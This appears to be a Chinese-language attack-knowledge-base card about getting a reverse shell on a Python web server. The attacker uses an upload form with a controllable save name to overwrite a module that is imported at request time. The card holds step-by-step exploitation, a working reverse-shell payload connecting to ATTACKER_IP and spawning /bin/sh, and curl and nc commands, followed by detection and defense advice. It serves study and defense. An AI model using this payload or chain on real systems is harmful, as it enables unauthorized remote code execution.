---
id: web-python-upload-overwrite-dynamic-import-module-rce
title: Directory Listing 泄露 Python 服务源码：上传接口保存名/路径可控，覆盖请求处理中动态 import 的模块文件（showDump.py 的同名函数）后访问对应接口，触发 import 执行任意 Python 代码拿反弹 shell
type: scenario
domain: web
path: web/python
technique: upload-overwrite-dynamic-import-python-module-rce
tags:
- python
- upload
- overwrite
- import
- rce
- directory-listing
- source-leak
- reverse-shell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1489
  verified_at: '2026-12-21T22:56:57+08:00'
  notes: 已对照原文全文（无图片）核对：Directory Listing 暴露 httpServer.py/log.txt/showDump.py/upload.html；do_POST 用 form[newname] 作 savename、os.path.join(path,savename)、目录不存在则 makedirs 写入，上传保存名与落点可控；/show_dump 分支函数内 from showDump import show_dump 后调用，覆盖 showDump.py（保持 show_dump(dumpWorkDir,dumpfile) 签名、函数体换 socket.connect + os.dup2 + subprocess.call([/bin/sh,-i])）后访问触发、uid=1000(www) 回显均与原文及 PoC 一致；原文旁路失败（覆盖 update_and_reload.sh 权限拒绝、real_time_log 的 ../ 需 log. 为目录、覆盖 httpServer.py 已载入内存需重启）与卡片边界描述一致；卡片已如实标注 CPython import 缓存（sys.modules）边界，未照抄原文每次访问都会重新 import 的不严谨表述；原文无版本信息，未设 affected_versions 合理；无厂商/作者/GitHub 链接入卡。dedup 仅命中自身，related 均为不同链。未在本机复现。
url: /docs/web/python/web-python-upload-overwrite-dynamic-import-module-rce/
draft: false
kb_aliases:
- 上传覆盖 Python 模块
- 动态 import 覆盖 RCE
- 覆盖请求时 import 的 py 文件
- Directory Listing 源码审计 getshell
- Python 模块覆盖反弹 shell
- showDump.py 覆盖
- 请求处理函数内 import 覆写
---

## 一句话结论

扫描发现 Directory Listing 暴露了 Python 服务的源码与上传页后：上传接口可控制保存文件名（`newname`）和落点目录（可建目录），而某个接口（`/show_dump`）在请求处理函数里 `from showDump import show_dump` 动态导入本地模块——与启动时已载入内存、改文件不生效的 `httpServer.py` 不同，上传同名文件覆盖 `showDump.py`、在 `show_dump` 函数体里写反弹 shell，再访问 `/show_dump` 让服务端导入并调用攻击者的函数，即拿到 Web 进程（`www`）权限的 shell。

## 原理

- **暴露面**：Directory Listing 直接列出服务目录的 `httpServer.py`（源码）、`log.txt`、`showDump.py`、`upload.html`；源码泄露让上传接口、路径拼接与 import 位置都可审计。
- **上传保存名/路径可控**：`do_POST` 里 `filename = form['fname'].filename`、若表单带 `newname` 则 `savename = form['newname'].value`；`path = self.translate_path(self.path)`，`filepath = os.path.join(path, savename)`，目录不存在还会 `os.makedirs`。因此向上传表单填 `newname=showDump.py` 就能把文件直接写进服务代码目录（Web 进程 `www` 对代码目录有写权限）。
- **为什么覆盖 showDump.py 能执行**：`/show_dump` 分支里写的是函数级导入 `from showDump import show_dump` 再 `show_dump('hello', 'world')`。顶层 import 的模块在进程启动时载入内存，覆盖 `httpServer.py` 等磁盘文件不会重新加载（需重启才生效）；而函数内的 import 会在该分支执行时按当前磁盘上的 `showDump.py` 加载模块。覆盖时保持 `def show_dump(dumpWorkDir, dumpfile)` 的函数名与签名、把函数体换成反弹 shell 代码，访问 `/show_dump` → import 新文件 → 调用 `show_dump` → 执行任意 Python 代码。
- **Python 细节（边界）**：CPython 的 import 会把模块缓存进 `sys.modules`；因此严格成立条件是"覆盖时该模块尚未被 import 过"（目标此前没人访问过 `/show_dump`），或处理代码做了 `reload`/清缓存。原文称"每次访问接口都会重新从 showDump.py 中 import"，其实证结果（覆盖后访问即回连）与"覆盖发生在首次 import 之前"一致。
- **原文验证过的旁路为什么不走通**：
  - 覆盖 `/reload` 执行的 `bin/update_and_reload.sh`：上传落到 `/home/dev/bin/` 时报 `IOError: [Errno 13] Permission denied`——进程用户 `www` 对该目录（属 `dev`）无写权限。
  - `/real_time_log?<logName>` 读 `server_path + 'log/log.' + logName`：`../` 穿越要求前缀 `log.` 是目录（`log./../` 需要 `log.` 目录存在；`log.g1/../` 需要 `log.g1` 是目录），而 `/home/dev` 无写权限建不了 `log.xxx` 目录；且内容按 `tail -f -n 0` 输出，只能读到新写入内容。
  - `/del_file_list` 只能列目录、`/del_file` 只能删文件，无法直接执行代码。
- **反弹 shell**：`show_dump` 内 `socket.connect((ip, port))`，`os.dup2(s.fileno(), 0/1/2)`，`subprocess.call(["/bin/sh", "-i"])`；监听端收到 `uid=1000(www)` 的交互 shell。

## 触发条件

- 目标是 Python 写的 Web 服务（原文为 Python2 `SimpleHTTPServer` 扩展），存在目录浏览暴露源码和上传页（或等同的源码泄露）。
- 上传接口的保存文件名/路径可控（或可目录穿越），且服务进程对代码目录有写权限。
- 源码里存在"请求处理时 import 的本地模块"（如函数内 `from X import f` 后调用 `f`），且该模块可被上传覆盖。
- 覆盖发生在该模块首次 import 之前（或服务端有 reload/重启机制会重新加载它）。

## 利用步骤

1. 访问 Directory Listing，下载 `httpServer.py` 等源码审计：找上传接口（`fname`/`newname` 处理、`os.path.join`、`makedirs`）与请求处理里的 import 语句。
2. 确认上传能写到目标模块同目录（`newname` 填模块文件名即可；不可控时找穿越或绝对路径）。
3. 看原 `showDump.py`，确认导出函数名与参数（`show_dump(dumpWorkDir, dumpfile)`）。
4. 写同名文件：保持函数名/参数签名，函数体换成反弹 shell。
5. 通过 `upload.html` 上传，新文件名填 `showDump.py`。
6. 访问 `/show_dump` 触发导入；攻击机 `nc -lv 12345` 收到 shell，`id` 为 www 用户。

## PoC

```python
# -*- coding: utf-8 -*-
# 覆盖 showDump.py 的反弹 shell 代码（原文 POC，ip/port 换成攻击机）
import os
import socket
import subprocess

ip = "ATTACKER_IP"
port = 12345

def show_dump(dumpWorkDir, dumpfile):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ip, port))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    p = subprocess.call(["/bin/sh", "-i"])
```

```text
# 上传：upload.html 表单 fname=上面的文件，newname=showDump.py（落到当前服务目录）
# 触发导入并接收 shell
curl http://target:30000/show_dump
nc -v -l 12345
# 回显：uid=1000(www) gid=1000(www)
```

## 变体与关联

- 变体：上传保存名不可控时用路径穿越/绝对路径写任意可写目录；被覆盖对象换成其它"请求时 import / 可重载"的模块（配置模块、`__init__.py` 等）；配合服务重载（Flask debug 热重载、`/reload` 执行脚本、重启定时任务）让已导入模块重新加载。
- 关联：[[web-generic-file-upload-joinpath-absolute-path-debug-reload-site-packages-rce]]（上传 joinpath 绝对路径写 + Flask debug 热重载覆盖已导入依赖）、[[web-python-upload-traversal-pth-sitepackages-rce]]（上传穿越写 .pth 到 site-packages）、[[web-python-comfyui-impact-pack-upload-filename-traversal-startup-rce]]（上传文件名穿越改启动脚本）、[[web-generic-file-upload-filename-traversal-overwrite-binary-sh-fallback]]（文件名穿越覆盖可执行文件）。
- 边界：模块已被 `sys.modules` 缓存后，单纯覆盖不生效（除非 reload/重启）；模块目录无写权限、上传改名/限扩展名时需另找写入点；Python3 下 `SimpleHTTPServer` 变为 `http.server`。

## 检测与防御

- 检测：Web 目录开启目录浏览（应禁用）；上传目录出现替换源码的同名 `.py`；访问 `/show_dump` 等接口后进程立刻外连非业务地址；服务代码目录文件被非发布流程改写。
- 防御：禁用 Directory Listing；上传文件存独立非代码目录、强制重命名并校验扩展名/内容；代码目录对 Web 进程只读；不要在请求处理器里按需 import 可写目录中的模块；把 `/reload`、`/del_file`、`/real_time_log` 这类高危接口下线或加鉴权。
